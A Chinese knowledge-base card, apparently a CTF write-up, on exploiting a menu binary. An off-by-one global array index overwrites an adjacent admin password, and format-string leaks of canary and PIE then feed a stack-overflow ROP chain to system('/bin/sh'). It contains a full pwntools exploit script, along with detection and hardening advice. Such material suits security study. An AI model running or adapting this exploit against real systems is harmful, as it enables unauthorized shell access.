---
id: binary-pwn-stack-global-ticket-array-index5-overwrite-password-admin-rop
title: 菜单全局数组下标检查 `>5` 放行 index 5：tickets[5] 写穿相邻随机口令进入 admin，再用 fmt 泄 canary/PIE + 栈溢出 ret2system
type: scenario
domain: binary
path: binary/pwn/stack
technique: global-array-boundary-index-overwrite-adjacent-password-admin-fmt-rop
tags:
- pwn
- stack
- global-array
- off-by-one
- password-bypass
- format-string
- canary
- ret2libc
- menu
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1173
  verified_at: '2026-12-13T16:55:06+08:00'
  notes: 已对照原文全文及44图核对：ticketcounter先自增后判断>5使index 5越界，第5次调用GrabNewTicket从tickets+0xA0覆盖password，adminpass的fmt泄canary/PIE与栈溢出ret2system与图文exp一致；已修正卡片草稿误写的第6次输入并改写数组空间表述；未填affected_versions
url: /docs/binary/pwn/stack/binary-pwn-stack-global-ticket-array-index5-overwrite-password-admin-rop/
draft: false
kb_aliases:
- ticket-bot-v2
- 数组下标 5 覆盖 password
- 全局数组越界写口令
- ticketcounter 边界检查
- admin fmt 泄 canary
- 菜单权限绕过 ret2system
---

## 一句话结论

菜单题的 `GrabNewTicket` 用"先自增再判断 `ticketcounter > 5` 就归零"来约束下标，实际允许下标恰为 5；而 `tickets` 起点到全局 `password` 只有 0xA4 字节（tickets=0x4040，password=0x40E4），第 5 次调用 `GrabNewTicket`（counter=5）时从 `tickets+0xA0=0x40E0` 起 `scanf("%32s")` 写 32 字节，正好覆盖随机初始化并用于 admin 登录的 `password`，改成可控值；输入 `b'a'*4+p32(1)` 把口令变为 1 后通过 `ServiceLogin` 进入 AdminMenu，admin 功能里同时有 `printf(nptr)` 格式化字符串（`%7$p` 泄 canary、`%9$p` 泄 PIE）与 `scanf("%s")` 栈溢出，先泄 puts@got 再 ret2system。

## 原理

- **下标归一化顺序错误**：`currentticketid = ++ticketcounter; if (ticketcounter > 5) ticketcounter = 0;`——先自增后判断 `>5`，因此 `ticketcounter` 取值序列为 1,2,3,4,5,0,...，**5 是合法下标**；而 `tickets` 起点到 `password` 只有 0xA4 字节（每项 0x20），下标 5 已越过数组尾部、写 0x20 字节到 `0x4040+0xA0=0x40E0`，覆盖其后的 seed/password。
- **相邻全局敏感变量**：`.bss` 中 `tickets` 之后紧邻 `password`（原文 `password` 在 0x40E4，`dd` 4 字节），`scanf("%32s", &tickets + 0x20*5)` 从 0x40E0 写 32 字节+NUL，正好覆盖 `password`（先在 0x40E0-0x40E3 放 `'aaaa'`，在 0x40E4 写 `p32(1)` 即口令=1）。
- **随机口令本来是权限门槛**：`init` 从 `/dev/urandom` 读 8 字节做 `srand` 种子并 `password = rand()`，`ServiceLogin` 用 `scanf("%d")` 读用户输入与 `password` 比较，不等就 `exit`。覆盖相邻变量绕过了这一检查，且无需知道随机值。
- **admin 功能的两条漏洞**：`adminpass()` 中 `char nptr[4]` 用 `scanf("%s", nptr)` 读入（无长度限制，栈溢出）后 `printf(nptr)`（格式化字符串）；需要分轮利用：
  - `%7$p` 读栈上 canary（偏移按帧校准，原文 8 字节十六进制两次读）；
  - `%9$p` 读 PIE 地址（返回地址），减去二进制内偏移得 elf base；
  - 栈溢出回填 `8 字节填充 + canary + saved rbp + pop rdi; puts@got; puts@plt; 回菜单地址` 泄 libc；
  - 最后 `pop rdi; /bin/sh; ret; system`（`ret` 做 16 字节对齐）getshell。
- **为什么算一条完整链**：菜单循环让每一轮都能重新进入 adminpass，把"泄 canary → 泄 PIE → 泄 libc → ret2system"拆成多轮完成；口令覆盖只做一次即可保持进入 admin。

## 触发条件

- 菜单程序有 tickets 全局数组（每项 0x20）与相邻的全局随机口令，口令用于 admin/特权菜单的登录判断。
- 下标检查为 `> N`（而非 `>= N` 或对写入长度做数组边界检查），且数组末项之后紧跟敏感变量。
- 写入函数为 `%32s` 一类可容纳到相邻变量偏移的定长/无界字符串读入。
- admin 功能存在格式化字符串与栈溢出，且可以反复进入（菜单循环）。
- 开启 canary/PIE 时，可通过 fmt 先泄 canary 与 PIE，再 ROP 泄 libc。

## 利用步骤

1. 读 `.bss` 布局：tickets 基址、每项大小、password 偏移（本例 0x4040/0x20/0x40E4）；确认 index 5 的写入区间覆盖 password。
2. 连续调用 `GrabNewTicket` 直到第 5 次（counter=5，不触发归零）；payload=`b'a'*4+p32(1)`，把 password 写成 1。
3. `ServiceLogin` 输入 1 通过口令检查进入 AdminMenu。
4. 在 adminpass 的 "Enter new Password" 处发 `%7$p`，按输出格式解析 canary（注意 canary 低字节 0x00 的打印形式）。
5. 再发 `%9$p` 解析返回地址，减去该二进制固定偏移得 PIE base；按帧偏移构造第一次 ROP：`填充 + canary + saved rbp + pop_rdi + puts@got + puts@plt + 回菜单`。
6. 接收 puts 输出的 libc 地址，计算 system、/bin/sh、ret 对齐 gadget；再经口令进入 admin，发 `填充 + canary + saved rbp + pop_rdi(ret对齐) + pop_rdi + /bin/sh + system` 拿 shell。
7. 若格式串参数槽与偏移不同，先发 `%p` 序列数槽位再重算。

## PoC

原文 exp 核心（偏移按目标重算；未在本机复现）：

```python
from pwn import *

def command(x): p.recvuntil(b'3. Service Login'); p.sendline(str(x).encode())
def new_ticket(c=b'a'):
    command(1); p.recvuntil(b'here'); p.sendline(c)
def admin_login(content, pwd=1):
    command(3); p.recvuntil(b'Password'); p.sendline(str(pwd).encode())
    p.recvuntil(b'Password'); p.sendline(b'1')
    p.recvuntil(b'Password'); p.sendline(content)

# 1) 用 index 5 越界覆盖相邻全局 password
for _ in range(4): new_ticket()
new_ticket(b'a'*4 + p32(1))       # tickets[5] -> 0x40E0；password(0x40E4)=1

# 2) 先泄 canary 与 PIE
admin_login(b'%7$p'); canary = int(p.recvuntil(b'\n')[:-1], 16)
admin_login(b'%9$p'); elf_base = int(p.recvuntil(b'\n')[:-1], 16) - 0x16a6

# 3) 泄 libc
payload = b'\x00'*8 + p64(canary) + p64(0) + p64(elf_base+0x18d3) + p64(elf_base+0x3F68) + p64(elf_base+0x1124) + p64(elf_base+0x1200)
admin_login(payload)
libc_base = u64(p.recvuntil(b'\n')[:-1].ljust(8, b'\x00')) - libc.sym['puts']

# 4) ret2system
payload = b'\x00'*8 + p64(canary) + p64(0) + p64(elf_base+0x18d4) + p64(elf_base+0x18d3) + p64(libc_base+next(libc.search(b'/bin/sh'))) + p64(libc_base+libc.sym['system'])
admin_login(payload)
p.interactive()
```

说明：`pop rdi` gadget 原文在 elf+0x18d3，`ret` 用 +0x18d4 对齐；下一次进入 admin 前需按提示重新选择口令（原文脚本再次发送 `a'*4+p32(1)`）。

## 变体与关联

- 关联：[[binary-pwn-stack-adjacent-local-variable-overwrite-check-bypass]]（栈上相邻局部变量改校验值放行分支）；本卡是**全局数组下标边界 + 相邻 .bss 口令**，且是菜单循环多轮利用。
- 关联：[[binary-pwn-format-string-canary-libc-leak-rop-system]]（同用 fmt 泄 canary/libc 再 ROP）；[[binary-pwn-stack-strcmp-nullbyte-read-overflow-ret2backdoor]]（口令校验被输入构造绕过）。
- 变体：下标检查改成 `>=` 后若仍有负下标/整数溢出可继续；相邻变量可能是权限 role、flag、函数指针而非 password。
- 边界：password 不邻接 tickets、写入长度不足到相邻变量、`scanf("%32s")` 后立即校验并退出、canary/PIE 无法泄露时链断。

## 检测与防御

- 开发侧：数组下标统一 `>=` 边界检查并用独立长度变量；敏感全局变量（口令、权限标志）与用户可写数组隔离/加 canary 检测；口令用恒定时间比较且由服务端会话持有，不放在可被相邻写覆盖的全局。
- 加固：编译加 PIE/Canary/Stack Protector；开启 `_FORTIFY_SOURCE`（`scanf` 宽度检查）。
- 检测：短时间连续 `GrabNewTicket` 到上限并提交含非打印字符的定长输入；admin 登录前出现 `password` 被改写；格式化字符串特征（`%7$p`、`%9$p`）与随后 ROP。
